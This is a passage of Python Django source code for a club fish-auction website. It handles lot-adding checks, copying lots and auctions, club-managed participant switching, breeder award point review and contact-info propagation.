        ).values_list("pk", flat=True)
    )
    if not candidate_ids:
        return None
    winner = AuctionTOS.objects.get(pk=secrets.choice(candidate_ids))
    winner.door_prize_called = timezone.now()
    winner.save(update_fields=["door_prize_called"])
    auction.create_history(
        applies_to="USERS",
        action=f"Picked door prize winner {winner.name}",
        user=acting_user,
    )
    return winner


# Why lots can't be added; each caller picks its own wording.
LOT_ADD_BLOCK_NO_TOS = "no_tos"
LOT_ADD_BLOCK_SELLING_NOT_ALLOWED = "selling_not_allowed"
LOT_ADD_BLOCK_SUBMISSION_ENDED = "submission_ended"
LOT_ADD_BLOCK_BULK_DISABLED = "bulk_disabled"


def lot_add_block(auction, tos, is_admin, *, bulk=True):
    """``(code, message)`` for why lots can't be added here, or ``None``.

    Shared by bulk add and the palette's ``add_lot``. Admins skip all but the join check.
    ``bulk=False`` skips only ``allow_bulk_adding_lots``, which is about the page, not selling.
    """
    if not tos:
        return LOT_ADD_BLOCK_NO_TOS, "You can't add lots until you join this auction"
    if not tos.selling_allowed and not is_admin:
        return LOT_ADD_BLOCK_SELLING_NOT_ALLOWED, "You don't have permission to add lots to this auction"
    if not is_admin and tos.user_id and auction.user_banned_by_admins(tos.user):
        return LOT_ADD_BLOCK_SELLING_NOT_ALLOWED, "You've been banned from selling lots in this auction"
    if tos.needs_pickup_location and not is_admin:
        return LOT_ADD_BLOCK_SELLING_NOT_ALLOWED, "Pick your pickup location on the auction's page before you sell"
    if not tos.can_sell and not is_admin:
        return LOT_ADD_BLOCK_SELLING_NOT_ALLOWED, "You're holding your lots for the second pickup, so you can't sell"
    if not is_admin and not auction.can_submit_lots:
        if auction.lot_submission_start_date and timezone.now() < auction.lot_submission_start_date:
            return LOT_ADD_BLOCK_SUBMISSION_ENDED, f"Lot submission hasn't opened yet for {auction}"
        return LOT_ADD_BLOCK_SUBMISSION_ENDED, f"Lot submission has ended for {auction}"
    if bulk and not is_admin and not auction.allow_bulk_adding_lots:
        return (
            LOT_ADD_BLOCK_BULK_DISABLED,
            "Bulk adding lots has been disabled in this auction, add your lots one at a time using this form",
        )
    return None


def _lot_name_key(name):
    """A lot name as people would call it the same: case, spacing and punctuation ignored."""
    return " ".join(re.sub(r"[\W_]+", " ", str(name or "")).casefold().split())


def same_name_hint(auction, tos, lot_name, exclude_pk=None, fence=None):
    """One short line when ``tos`` already has a lot of the same (normalised) name in ``auction``, else "".

    Only a hint: people add two of the same thing on purpose, so callers show it and never block. *fence*
    wraps the name when the line goes to an assistant, which must not read a lot name as its own words.
    """
    key = _lot_name_key(lot_name)
    if not key or not tos:
        return ""
    from .models import Lot

    names = Lot.objects.filter(auction=auction, auctiontos_seller=tos, is_deleted=False).exclude(pk=exclude_pk)
    for existing in names.values_list("lot_name", flat=True):
        if _lot_name_key(existing) == key:
            shown = fence(str(lot_name).strip()) if fence else str(lot_name).strip()
            return f"You already have a lot called {shown} here."
    return ""


def save_new_lot(lot, *, auction, tos, added_by):
    """Attach a new lot to seller and auction and save it. The caller recalculates the seller's invoice
    (bulk add does it once per batch).
    """
    lot.auctiontos_seller = tos
    lot.auction = auction
    # lot_owner, not tos.user: an unlinked TOS would leave lot.user null and lock the seller out.
    owner = tos.lot_owner(added_by)
    if owner:
        lot.user = owner
    lot.added_by = added_by
    lot.save()
    return lot


def recalculate_seller_invoice(auction, tos):
    """Ensure the seller has an invoice for this auction and recalculate it."""
    from .models import Invoice

    invoice = Invoice.for_participant(tos, auction)
    invoice.recalculate()
    return invoice


# ---------------------------------------------------------------------------
# Copying a lot ("Copy to new lot")
# ---------------------------------------------------------------------------
#
# The web button pre-fills a form; the palette's add_lot creates the lot outright. Both use these.


#: The lot fields "Copy to new lot" carries over.
CLONE_LOT_FIELDS = (
    "lot_name",
    "quantity",
    "species",
    "species_category",
    "summernote_description",
    "i_bred_this_fish",
    "reserve_price",
    "buy_now_price",
    "reference_link",
    "donation",
    "custom_checkbox",
    "custom_field_1",
    "custom_dropdown",
)


def user_can_clone_lot(user, lot) -> bool:
    """Whether *user* may copy *lot*: their own lots only (superusers: any)."""
    if not (user and lot):
        return False
    if getattr(user, "is_superuser", False):
        return True
    return bool(lot.user_id and lot.user_id == user.pk)


#: Each custom field, with the auction setting that names it. A value only means something under its
#: name, so a copy keeps it only where the new auction calls the field the same thing.
CLONE_CUSTOM_FIELD_NAMES = {
    "custom_checkbox": "custom_checkbox_name",
    "custom_field_1": "custom_field_1_name",
    "custom_dropdown": "custom_dropdown_name",
}
_CUSTOM_FIELD_BLANK = {"custom_checkbox": False, "custom_field_1": "", "custom_dropdown": ""}


def _same_field_name(a, b) -> bool:
    return bool(a and b) and a.strip().casefold() == b.strip().casefold()


def lot_has_auction_default_minimum(lot) -> bool:
    """Whether *lot*'s minimum bid is just its auction's minimum, rather than one the seller chose."""
    return bool(lot.auction_id) and lot.reserve_price == lot.auction.minimum_bid


def clone_lot_values(lot, target_auction=None) -> dict:
    """The values a copy of *lot* starts with. Foreign keys come back as instances (form ``initial``); a
    caller building form data swaps in pks. The scientific name is kept unless the target auction has
    the field off.

    Given the auction the copy goes into, a minimum bid that was only the old auction's minimum becomes
    the new one's, and a custom field's value is kept only if both auctions give the field the same name.
    """
    values = {field: getattr(lot, field) for field in CLONE_LOT_FIELDS}
    if target_auction is None:
        return values
    if lot_has_auction_default_minimum(lot):
        values["reserve_price"] = target_auction.minimum_bid
    for field, name_setting in CLONE_CUSTOM_FIELD_NAMES.items():
        old_name = getattr(lot.auction, name_setting, "") if lot.auction_id else ""
        if not _same_field_name(old_name, getattr(target_auction, name_setting, "")):
            values[field] = _CUSTOM_FIELD_BLANK[field]
    return values


def clone_lot_hints(lot) -> dict:
    """What lot_form.html needs to redo ``clone_lot_values`` when the seller picks another auction."""
    auction = lot.auction if lot.auction_id else None
    return {
        "minimum_follows_auction": lot_has_auction_default_minimum(lot),
        "reserve_price": str(lot.reserve_price),
        "values": {
            "custom_checkbox": lot.custom_checkbox,
            "custom_field_1": lot.custom_field_1 or "",
            "custom_dropdown": lot.custom_dropdown or "",
        },
        "names": {field: (getattr(auction, setting, "") or "") for field, setting in CLONE_CUSTOM_FIELD_NAMES.items()},
    }


def copy_gift_card_code(original_lot, new_lot) -> bool:
    """Move a gift card code onto a copy, only when the original ended unsold with no bids.

    The code is never a form field, so a copy gets it here, server side. Anything that sold, or drew a
    bid, may have had its code emailed or be about to be, so the copy starts without one. It *moves*:
    the original is cleared (under a row lock) so one code never sits on two lots.
    """
    from .models import Bid, Lot

    if not original_lot.gift_card_code or original_lot.pk == new_lot.pk:
        return False
    with transaction.atomic():
        original = Lot.objects.select_for_update().filter(pk=original_lot.pk).first()
        if original is None or not original.gift_card_code:
            return False
        if original.sold or original.winner_id or original.auctiontos_winner_id or original.winning_price:
            return False
        if not (original.ended or not original.active):
            return False
        if Bid.objects.filter(lot_number=original).exists():
            return False
        new_lot.gift_card_code = original.gift_card_code
        new_lot.save(update_fields=["gift_card_code"])
        Lot.objects.filter(pk=original.pk).update(gift_card_code="")
        original_lot.gift_card_code = ""
    return True


def copy_lot_images(original_lot, new_lot):
    """Copy every image from *original_lot* onto the saved *new_lot*. Returns the new rows.

    Rows share the file and Cloudflare image. A picture of a sold lot becomes "representative".
    """
    from easy_thumbnails.files import get_thumbnailer

    from .models import LotImage

    copies = []
    for original_image in LotImage.objects.filter(lot_number=original_lot.lot_number):
        new_image = LotImage.objects.create(
            createdon=original_image.createdon,
            lot_number=new_lot,
            image_source=original_image.image_source,
            is_primary=original_image.is_primary,
            auto_added=original_image.auto_added,
            url=original_image.url,
        )
        if original_image.image:
            new_image.image = get_thumbnailer(original_image.image)
            new_image.cloudflare_image_id = original_image.cloudflare_image_id
        if original_lot.winner and original_image.image_source == "ACTUAL":
            new_image.image_source = "REPRESENTATIVE"
        new_image.save()
        copies.append(new_image)
    return copies


PLACEHOLDER_RULES_TEXT = "You should remove this line and edit this section to suit your auction."


def promotion_problem(auction, description=None) -> str:
    """Why *auction* can't be promoted yet, or "". One rule for the rules page and the banner's button;
    *description* is the rules text being saved, where the page has one."""
    import re

    pattern = r"^(test|mock|trial|example)([-_]|$)|([-_])(test|mock|trial|example)([-_]|$)"
    if re.search(pattern, auction.slug, re.IGNORECASE):
        return "Test auctions cannot be promoted."
    if not auction.admin_checklist_location_set:
        return "Set the location before promoting this auction"
    text = (auction.summernote_description if description is None else description) or ""
    if PLACEHOLDER_RULES_TEXT in text:
        return (
            "Edit the text in the rules section above before promoting this auction.  "
            "There's still placeholder text in there that needs to be removed."
        )
    creator = auction.created_by
    # No creator (the account was deleted) is as untrusted as an unvetted one.
    if creator is None or not creator.userdata.is_trusted:
        return "Your account doesn't have permission to promote auctions."
    return ""


def promoting_makes_it_the_clubs_current_auction(auction, was_promoted) -> bool:
    """Turning promotion on makes an auction its club's current one. True if it did.

    Only on the transition, so saving an unrelated setting doesn't steal the club's current auction.
    """
    if was_promoted or not auction.promote_this_auction or not auction.club_id:
        return False
    club = auction.club
    if club.current_auction_id == auction.pk:
        return False
    club.current_auction = auction
    club.save(update_fields=["current_auction"])
    return True


def auction_date_warnings(auction, zone) -> list[str]:
    """What the edit page says about an auction's dates once they're saved. ``zone`` is the reader's: a
    start that is midnight only in UTC is not a midnight start.
    """
    warnings = []
    if (
        auction.use_check_in_mode
        and not auction.is_online
        and auction.online_bidding != "disable"
        and auction.date_online_bidding_starts
        and auction.date_online_bidding_starts < auction.date_start
    ):
        warnings.append(
            "This auction uses check-in mode, so users can't bid until they've been checked in at the event.  "
            "Online bidding is set to open before the auction starts, but no one will be able to bid online "
            "until they've been checked in."
        )
    important = auction.date_end if auction.is_online else auction.date_start
    if important:
        local = important.astimezone(zone)
        if local.hour == 0 and local.minute == 0:
            warnings.append(
                f"Don't set your {'end' if auction.is_online else 'start'} time to midnight, users will find it "
                "confusing.  Use 23:59 instead."
            )
    return warnings


#: Auction settings a copy inherits. A field missing here is reset to the default on copy.
#: ``tests.AuctionCloneCustomFieldsTests`` fails if the custom fields form outgrows it.
AUCTION_FIELDS_TO_CLONE = [
    "is_online",
    "summernote_description",
    "lot_entry_fee",
    "unsold_lot_fee",
    "winning_bid_percent_to_club",
    "first_bid_payout",
    "club_member_discount",
    "sealed_bid",
    "max_lots_per_user",
    "allow_additional_lots_as_donation",
    "use_categories",
    "bump_cost",
    "is_chat_allowed",
    "lot_promotion_cost",
    "online_bidding",
    "pre_register_lot_discount_percent",
    "only_approved_sellers",
    "only_approved_bidders",
    "email_users_when_invoices_ready",
    "post_auction_survey",
    "invoice_payment_instructions",
    "minimum_bid",
    "winning_bid_percent_to_club_for_club_members",
    "lot_entry_fee_for_club_members",
    "registration_fee",
    "registration_fee_for_club_members",
    "require_phone_number",
    "buy_now",
    "reserve_price",
    "tax",
    "advanced_lot_adding",
    "date_online_bidding_starts",
    "date_online_bidding_ends",
    "allow_deleting_bids",
    "auto_add_images",
    "message_users_when_lots_sell",
    "label_print_fields",
    "use_scientific_name",
    "force_donation_threshold",
    "use_quantity_field",
    "use_custom_checkbox_field",
    "custom_checkbox_name",
    "custom_field_1",
    "custom_field_1_name",
    "use_reference_link",
    "use_description",
    "use_custom_dropdown_field",
    "custom_dropdown_name",
    "use_custom_random_field",
    "custom_random_name",
    "allow_bulk_adding_lots",
    "copy_users_when_copying_this_auction",
    "use_donation_field",
    "use_i_bred_this_fish_field",
    "use_seller_dash_lot_numbering",
    "enable_online_payments",
    "enable_square_payments",
    "add_membership_fee_to_invoices_for_expired_members",
    "send_club_welcome_letter",
    "alternate_split_mode",
    "alternative_split_label",
    "google_drive_link",
    "only_whole_dollar_bids",
    "club",
    "manage_users_through_club",
    "allow_self_checkin",
    "exact_location_set",
]

#: Participant columns about one auction rather than the person, blanked when people are copied.
#: ``checked_in`` would open check-in mode with everyone through the door; ``possible_duplicate``
#: points at the old auction. Name, contact, bidder number, memo and permissions are carried.
PER_RUN_TOS_STATE = {
    "checked_in": None,
    "door_prize_called": None,
    "confirm_email_sent": False,
    "second_confirm_email_sent": False,
    "print_reminder_email_sent": False,
    "hold_for_second_pickup": False,
    "marked_off_first_pickup": None,
    "marked_off_second_pickup": None,
    "time_spent_reading_rules": 0,
    "possible_duplicate": None,
    # The copy made the row, not a join.
    "created_by_joining": False,
}

DEFAULT_AUCTION_DESCRIPTION = """
            <h4>General information</h4>
            You should remove this line and edit this section to suit your auction.
            Use the formatting here as an example.<br><br>
            <h4>Rules</h4>
            <ul><li>You cannot sell anything banned by state law.</li>
            <li>All lots must be properly bagged.  No leaking bags!</li>
            <li>You do not need to be a club member to buy or sell lots.</li></ul>"""


def auction_to_copy(user):
    """The auction "copy my last auction" means, or ``None``. By ``-date_start``: in-person auctions have
    no ``date_end``.
    """
    from .models import Auction

    for auction in Auction.objects.exclude(is_deleted=True).filter(created_by=user).order_by("-date_start")[:20]:
        if auction.permission_check(user):
            return auction
    return None


def clone_auction(source, *, title, date_start, created_by, note=""):
    """Create a new auction from ``source``, minus its dates and bids.

    Shared by the create page's copy button and ``palette_actions.create_auction``. Copies
    :data:`AUCTION_FIELDS_TO_CLONE`, pickup locations (times shifted), dropdown and random options, and people
    (minus :data:`PER_RUN_TOS_STATE`) when the source says so and the copy isn't club-managed. Dates
    keep the source's offsets.
    """
    from .models import Auction, AuctionDropdown, AuctionRandomOption, PickupLocation

    auction = Auction(title=title, created_by=created_by, date_start=date_start)
    # Never inherited: promotion is a decision made each time.
    auction.promote_this_auction = False
    for field in AUCTION_FIELDS_TO_CLONE:
        setattr(auction, field, getattr(source, field))
    run_duration = timezone.timedelta(days=7)
    online_bidding_start_diff = timezone.timedelta(days=7)
    online_bidding_end_diff = timezone.timedelta(minutes=0)
    lot_submission_end_date_diff = timezone.timedelta(minutes=0)
    if source.date_end:
        run_duration = source.date_end - source.date_start
    if source.date_online_bidding_starts:
        online_bidding_start_diff = source.date_start - source.date_online_bidding_starts
    if source.date_online_bidding_ends:
        online_bidding_end_diff = source.date_start - source.date_online_bidding_ends
    if source.lot_submission_end_date:
        lot_submission_end_date_diff = source.date_start - source.lot_submission_end_date
    # There is no cloned_from column; finish_new_auction writes the source into the history.
    if not auction.summernote_description:
        auction.summernote_description = DEFAULT_AUCTION_DESCRIPTION
    if auction.is_online:
        auction.date_end = auction.date_start + run_duration
        if not auction.lot_submission_end_date:
            auction.lot_submission_end_date = auction.date_end
        if not auction.lot_submission_start_date:
            auction.lot_submission_start_date = auction.date_start
    else:
        auction.date_end = None
        if not auction.lot_submission_end_date:
            auction.lot_submission_end_date = auction.date_start - lot_submission_end_date_diff
        if not auction.lot_submission_start_date:
            auction.lot_submission_start_date = auction.date_start - run_duration
        if not auction.date_online_bidding_starts:
            auction.date_online_bidding_starts = auction.date_start - online_bidding_start_diff
        if not auction.date_online_bidding_ends:
            auction.date_online_bidding_ends = auction.date_start - online_bidding_end_diff
    auction.save()

    for location in PickupLocation.objects.filter(auction=source):
        location.pk = None  # duplicate all fields
        if location.name == str(source):
            location.name = str(auction)
        location.auction = auction
        auction_time = source.date_end or source.date_start
        if location.pickup_time:
            first_time_diff = location.pickup_time - auction_time
            location.pickup_time = (auction.date_end or auction.date_start) + first_time_diff
        if location.second_pickup_time:
            second_time_diff = location.second_pickup_time - auction_time
            location.second_pickup_time = (auction.date_end or auction.date_start) + second_time_diff
        location.save()

    # Club-managed auctions never copy people: participants are the club's members, and check-in mode
    # exists to create rows at the door.
    if source.copy_users_when_copying_this_auction and not auction.is_club_managed:
        for tos in AuctionTOS.objects.filter(auction=source):
            # save() resets bid permissions on a new row; restore them after.
            original_bid_permission = tos.bidding_allowed
            tos.pk = None
            tos.createdon = None
            tos.auction = auction
            tos.manually_added = True
            for field, blank in PER_RUN_TOS_STATE.items():
                setattr(tos, field, blank)
            if tos.pickup_location.name == str(source):
                new_location_name = str(auction)
            else:
                new_location_name = tos.pickup_location.name
            new_location = PickupLocation.objects.filter(auction=auction, name=new_location_name).first()
            if new_location:
                tos.pickup_location = new_location
                tos.save()
                tos.bidding_allowed = original_bid_permission
                tos.save()  # see comment above

    for model in (AuctionDropdown, AuctionRandomOption):
        for option in model.objects.filter(auction=source).order_by("createdon", "pk"):
            model.objects.create(auction=auction, user=option.user, value=option.value)

    finish_new_auction(auction, created_by, copied_from=source, note=note)
    return auction


def switch_to_club_managed(auction, acting_user):
    """Manage a copied auction's people through its club instead of copying them, from the auction page's
    banner (``Auction.offers_club_managed_switch``). Everyone the copy brought along is first added to the
    club, matched by account, then email, so nobody is added twice (somebody with no email is added as they
    are: a name is not enough to say two rows are one person); then the auction is switched to adding every club
    member, and the auction's helpers keep their admin rights. A new member keeps their bidder number when the club has it free, and their bidding
    and selling permissions. Returns False, changing nothing, when the auction no longer qualifies.
    """
    from django.db import transaction

    from .forms import AuctionEditForm
    from .views.base import check_club_permission

    with transaction.atomic():
        locked = Auction.objects.select_for_update().get(pk=auction.pk)
        if not locked.offers_club_managed_switch:
            return False
        club = locked.club
        if not check_club_permission(acting_user, club, "permission_manage_auctions"):
            return False
        added = 0
        seen = set()
        admins = set()
        while True:
            # A locking read, again until it finds nothing new: a join committed meanwhile is carried over too,
            # instead of being deleted by the rebuild below without ever reaching the club.
            rows = list(
                AuctionTOS.objects.select_for_update()
                .filter(auction=locked)
                .exclude(pk__in=seen)
                .select_related("user")
                .order_by("createdon", "pk")
            )
            if not rows:
                break
            for tos in rows:
                seen.add(tos.pk)
                name = (tos.name or "").strip()
                if name == "Unknown":
                    name = ""
                if not (tos.user_id or tos.email or name or tos.phone_number):
                    # Nothing that says who this was.
                    continue
                member, created = find_or_create_club_member(
                    club,
                    locked,
                    user=tos.user,
                    name=name,
                    email=(tos.email or "").strip(),
                    phone_number=tos.phone_number or "",
                    address=tos.address or "",
                    bidder_number=tos.bidder_number or "",
                    added_by=acting_user,
                    bidding_allowed=tos.bidding_allowed,
                    selling_allowed=tos.selling_allowed,
                    # Switching isn't a new join, so no welcome letter.
                    send_welcome_email=False,
                )
                added += int(created)
                if tos.is_admin:
                    admins.add(member.pk)
        locked.manage_users_through_club = "all"
        locked.copy_users_when_copying_this_auction = False
        locked.save(update_fields=["manage_users_through_club", "copy_users_when_copying_this_auction"])
        AuctionEditForm._rebuild_auctiontos_from_club(locked)
        # Helpers stay helpers: being an auction admin belongs to the auction, not the club.
        AuctionTOS.objects.filter(auction=locked, clubmember__in=admins).update(is_admin=True)
        locked.create_history(
            applies_to="USERS",
            action=f"Switched to managing users through {club}, adding {added} people to the club",
            user=acting_user,
        )
    return True


def finish_new_auction(auction, created_by, *, copied_from=None, note=""):
    """The bookkeeping every new auction gets: a history line, the creator's club if permitted,
    ``last_auction_used``, and the club's admins as auction admins. ``note`` is ``palette_actions.via``.
    """
    from .views import check_club_permission
    from .views.auction_pages import _add_club_admins_as_auction_tos

    action = "Created auction"
    if copied_from:
        action += f" by copying {copied_from}"
    if note:
        action += f" {note}"
    auction.create_history(applies_to="RULES", action=action, user=created_by)
    # The creator's club, if they have admin or manage_auctions there.
    if not auction.club:
        creator_club = created_by.userdata.club
        if creator_club and (
            check_club_permission(created_by, creator_club, "permission_admin")
            or check_club_permission(created_by, creator_club, "permission_manage_auctions")
        ):
            auction.club = creator_club
            auction.save(update_fields=["club"])
            auction.create_history(
                applies_to="RULES",
                action=f"Automatically associated with club '{creator_club}' based on auction creator's preferences.",
                user=None,
            )
    if auction.club and auction.use_scientific_name and not auction.club.keeps_aquatic:
        # The species list is fish, plants and inverts; a reptile club's lots would match nothing.
        auction.use_scientific_name = False
        auction.save(update_fields=["use_scientific_name"])
    created_by.userdata.last_auction_used = auction
    created_by.userdata.save(update_fields=["last_auction_used"])
    # Also called from PickupLocationsCreate, once a location exists.
    _add_club_admins_as_auction_tos(auction, created_by)


def clubs_to_link(auction, user):
    """The clubs the auction page offers to file a club-less *auction* under, for its creator: every club
    they may file auctions in (the edit form's own rule: admin, edit club or manage auctions). Empty for
    a superuser, whose list would be every club, once dismissed, and in single-club mode."""
    from django.conf import settings
    from django.db.models import Q

    from .models import Club

    if (
        auction.club_id
        or auction.dismissed_link_club_banner
        or not user.is_authenticated
        or user.is_superuser
        or auction.created_by_id != user.pk
        or getattr(settings, "SINGLE_CLUB_MODE", False)
    ):
        return []
    ids = (
        ClubMember.objects.filter(user=user, is_deleted=False)
        .filter(Q(permission_admin=True) | Q(permission_edit_club=True) | Q(permission_manage_auctions=True))
        .values_list("club_id", flat=True)
    )
    return list(Club.objects.filter(pk__in=ids).order_by("name"))


def club_needs_an_auction(club, now=None):
    """True when *club* has no current auction: none at all, or its latest ended over a day ago. An
    in-person auction with no end counts from its start."""
    from datetime import timedelta

    from django.db.models import Q

    now = now or timezone.now()
    cutoff = now - timedelta(hours=24)
    current = Auction.objects.filter(club=club, is_deleted=False).filter(
        Q(date_end__gt=cutoff) | Q(date_end__isnull=True, date_start__gt=cutoff)
    )
    return not current.exists()


#: How recently a club's auction must have been made to be offered as the one to copy.
COPY_WINDOW = timedelta(days=548)


def club_auctions_to_copy(user, club, now=None) -> dict:
    """The club's last online and last in-person auction made in the past 18 months (one *user* may copy),
    as ``{"online": auction or None, "in_person": auction or None}``."""
    since = (now or timezone.now()) - COPY_WINDOW
    found = {"online": None, "in_person": None}
    recent = Auction.objects.filter(club=club, is_deleted=False, date_posted__gte=since).order_by("-date_posted")
    for auction in recent[:20]:
        key = "online" if auction.is_online else "in_person"
        if found[key] is None and auction.permission_check(user):
            found[key] = auction
        if all(found.values()):
            break
    return found


def can_start_club_auction(user, club) -> bool:
    """Whether *user* may create an auction for *club*: the create page's gate and the club's own."""
    from .views.base import check_club_permission

    if not user.is_authenticated:
        return False
    if not (user.is_superuser or getattr(getattr(user, "userdata", None), "can_create_club_auctions", False)):
        return False
    return check_club_permission(user, club, "permission_manage_auctions")


def link_auction_to_club(auction, club, *, note, actor=None, grant_admin=True):
    """Attach an auction to a club after the fact, and optionally make its creator a club admin.

    For organizers whose auctions predate their club. Shared by ``LinkAuctionsToClub`` and the
    ``link_auction_to_club`` proposal on ``/mcp/admin/``. ``save()``, not ``update()``: attaching a
    club books settled invoices to the club ledger. Returns True when an admin was granted.
    """
    auction.club = club
    auction.save(update_fields=["club"])
    auction.create_history(applies_to="RULES", action=f"Assigned to club '{club}' {note}.", user=actor)
    if grant_admin and auction.created_by:
        return ensure_club_admin(club, auction.created_by, note=note, actor=actor)
    return False


def ensure_club_admin(club, user, *, note, actor=None):
    """Make ``user`` an admin of ``club``, reusing their membership row. True only when newly granted.
    Contact fields are filled from the account without overwriting the club's.
    """
    member = ClubMember.objects.filter(club=club, user=user, is_deleted=False).first()
    if member and member.permission_admin:
        return False
    if not member:
        member = ClubMember(club=club, user=user, source="manually_added")
    userdata = getattr(user, "userdata", None)
    member.name = member.name or user.get_full_name() or user.username
    if not member.email:
        member.email = user.email or None
    if not member.phone_number:
        member.phone_number = getattr(userdata, "phone_number", None) or None
    if not member.address:
        member.address = getattr(userdata, "address", None) or ""
    member.permission_admin = True
    member.save()
    ClubHistory.objects.create(
        club=club,
        user=actor,
        action=f"Granted admin permissions to {member.name} {note}.",
        applies_to="MEMBERS",
        member=member,
    )
    return True


# --- breeder award points ----------------------------------------------------


def bap_review_lots(club):
    """Every lot in this club's auctions its points desk could decide on; the Pending BAP page's base
    queryset. Status filtering is ``filters.ClubBapLotFilter``. ``Exists(matching_member)`` keeps
    strangers' lots at shared auctions out.
    """
    from django.db.models import Exists, OuterRef, Q

    from .models import ClubMember, Lot

    matching_member = ClubMember.objects.filter(
        club=club,
        is_deleted=False,
    ).filter(
        Q(user=OuterRef("auctiontos_seller__user"))
        | Q(user=OuterRef("user"))
        | Q(email__iexact=OuterRef("auctiontos_seller__email"))
    )
    # A lot ended by being removed never closed for real.
    lots = Lot.objects.filter(auction__club=club, is_deleted=False, active=False).exclude(
        banned=True, removed_while_open=True
    )
    if club.only_sold_lots:
        lots = lots.filter(auctiontos_winner__isnull=False, winning_price__isnull=False)
    return (
        lots.filter(Exists(matching_member))
        .select_related("auctiontos_seller__user", "auction__club", "species_category", "species__parent")
        .prefetch_related("bap_award")
        .order_by("-date_end")
    )


#: The three decisions on a lot's points. ``undo`` returns it to pending.
BAP_DECISIONS = ("approve", "deny", "undo")


def review_lot_points(lot, club, *, acting_user, decision, bap=0, hap=0, cap=0):
    """Approve, deny or undo one lot's breeder award points. Returns the ``BapAward`` or ``None``.

    The caller checks ``permission_manage_bap``. Every decision writes a history line, including undo.
    ``deny`` leaves ``bap_auto_reason`` alone: the site's own verdict stays visible.
    """
    from .models import BapAward

    if decision not in BAP_DECISIONS:
        message = f"{decision!r} is not one of {BAP_DECISIONS}"
        raise ValueError(message)
    seller = _bap_seller_name(lot)

    if decision == "undo":
        existing = BapAward.objects.filter(lot=lot).first()
        if not existing and not lot.manually_approved:
            # Nothing decided: a quiet no-op, since review_points is idempotent and hosts retry.
            return None
        undone_member = existing.club_member if existing else None
        if existing:
            existing.delete()
        lot.bap_points_awarded = 0
        lot.manually_approved = False
        lot.bap_auto_reason = lot.sold_lot_no_bap_reason or ""
        lot.save(update_fields=["bap_points_awarded", "manually_approved", "bap_auto_reason"])
        ClubHistory.objects.create(
            club=club,
            user=acting_user,
            action=f"Undid the points decision for {seller}: {lot.lot_name}",
            applies_to="BAP",
            member=undone_member,
        )
        return None

    if decision == "deny":
        existing = BapAward.objects.filter(lot=lot).first()
        rejected_member = existing.club_member if existing else None
        if existing:
            existing.delete()
        lot.bap_points_awarded = 0
        lot.manually_approved = True
        lot.save(update_fields=["bap_points_awarded", "manually_approved"])
        ClubHistory.objects.create(
            club=club,
            user=acting_user,
            action=f"Rejected BAP points for {seller}: {lot.lot_name}",
            applies_to="BAP",
            member=rejected_member,
        )
        return None

    bap, hap, cap = (max(0, int(value or 0)) for value in (bap, hap, cap))
    if not (bap or hap or cap):
        return None
    member = bap_member_for_lot(lot, club)
    if not member:
        return None
    award, _created = BapAward.objects.update_or_create(
        lot=lot,
        defaults={
            "club_member": member,
            "date": timezone.localtime(lot.date_end).date() if lot.date_end else timezone.localdate(),
            "points": bap,
            "hap_points": hap,
            "cap_points": cap,
            "awarded_by": acting_user,
        },
    )
    lot.bap_points_awarded = bap + hap + cap
    lot.manually_approved = True
    lot.bap_auto_reason = ""
    lot.save(update_fields=["bap_points_awarded", "manually_approved", "bap_auto_reason"])
    ClubHistory.objects.create(
        club=club,
        user=acting_user,
        action=f"Awarded {lot.bap_points_awarded} BAP point(s) to {seller} for {lot.lot_name}",
        applies_to="BAP",
        member=member,
    )
    return award


def bap_member_for_lot(lot, club):
    """The club member credited for this lot: its seller, by account then email (for members with no account)."""
    seller_user = lot.user or (lot.auctiontos_seller.user if lot.auctiontos_seller else None)
    seller_email = (lot.auctiontos_seller.email if lot.auctiontos_seller else None) or (
        seller_user.email if seller_user else None
    )
    member = None
    if seller_user:
        member = ClubMember.objects.filter(club=club, user=seller_user, is_deleted=False).first()
    if not member and seller_email:
        member = ClubMember.objects.filter(club=club, email__iexact=seller_email, is_deleted=False).first()
    return member


def _bap_seller_name(lot):
    """Whoever brought the lot, for a history line. ``LotBapPointsView._seller_name``, verbatim."""
    if lot.auctiontos_seller:
        return lot.auctiontos_seller.name
    if lot.user:
        return f"{lot.user.first_name} {lot.user.last_name}".strip() or lot.user.username or f"user #{lot.user.pk}"
    return f"lot #{lot.pk}"


#: How recent a participant row must be to receive a contact-info change. Older rows are a record
#: of who stood at a desk that day and are left alone.
CONTACT_INFO_RECENT_DAYS = 30


def recent_auctiontos_for(user):
    """Participant rows a contact-info change follows into. ``manually_added`` rows are skipped: the
    admin's version wins.
    """
    from datetime import timedelta

    cutoff = timezone.now() - timedelta(days=CONTACT_INFO_RECENT_DAYS)
    return AuctionTOS.objects.filter(
        user=user,
        manually_added=False,
        createdon__gte=cutoff,
    ).select_related("auction")


#: Session flag (not a querystring, which could be stripped into a redirect loop) for a gate that
#: needs a phone number.
CONTACT_GATE_NEEDS_PHONE = "contact_gate_needs_phone"


def missing_contact_info(user, *, require_phone=False):
    """Contact fields this person left blank, in page order. Empty when nothing is missing.

    Adding a lot needs name and address; creating an auction also needs a phone. The auction gate is
    also what puts the club picker in front of an organizer, without which their auction has no club.
    """
    userdata = getattr(user, "userdata", None)
    asked_for = {
        "first name": user.first_name,
        "last name": user.last_name,
        "address": getattr(userdata, "address", ""),
    }
    if require_phone:
        asked_for["phone number"] = getattr(userdata, "phone_number", "")
    return [label for label, value in asked_for.items() if not (value or "").strip()]


def readable_list(items):
    """``["a", "b", "c"]`` -> ``"a, b and c"``.  For putting a list inside a sentence."""
    items = list(items)
    if len(items) < 2:
        return "".join(items)
    return f"{', '.join(items[:-1])} and {items[-1]}"


def propagate_contact_info(user, userdata, *, acting_user=None):
    """Push a changed name, phone or address to the auctions and clubs holding a copy.

    Shared by the contact info page and ``update_contact_info``. Returns sentences naming what changed.
    """
    from .models import AuctionHistory

    acting_user = acting_user or user
    new_name = f"{user.first_name} {user.last_name}".strip()
    new_phone = userdata.phone_number
    new_address = userdata.address
    told: list[str] = []

    for tos in recent_auctiontos_for(user):
        changes = []
        if tos.name != new_name:
            changes.append(f"name from '{tos.name}' to '{new_name}'")
            tos.name = new_name
        if tos.phone_number != new_phone:
            changes.append(f"phone from '{tos.phone_number}' to '{new_phone}'")
            tos.phone_number = new_phone
        if tos.address != new_address:
            changes.append(f"address from '{tos.address}' to '{new_address}'")
            tos.address = new_address
        if changes:
            tos.save()
            AuctionHistory.objects.create(
                auction=tos.auction,
                user=acting_user,
                action=f"Updated contact info for {new_name}: " + ", ".join(changes),
                applies_to="USERS",
            )
            told.append(str(tos.auction))

    for club_member in ClubMember.objects.filter(user=user, is_deleted=False).select_related("club"):
        changes = []
        if club_member.name != new_name:
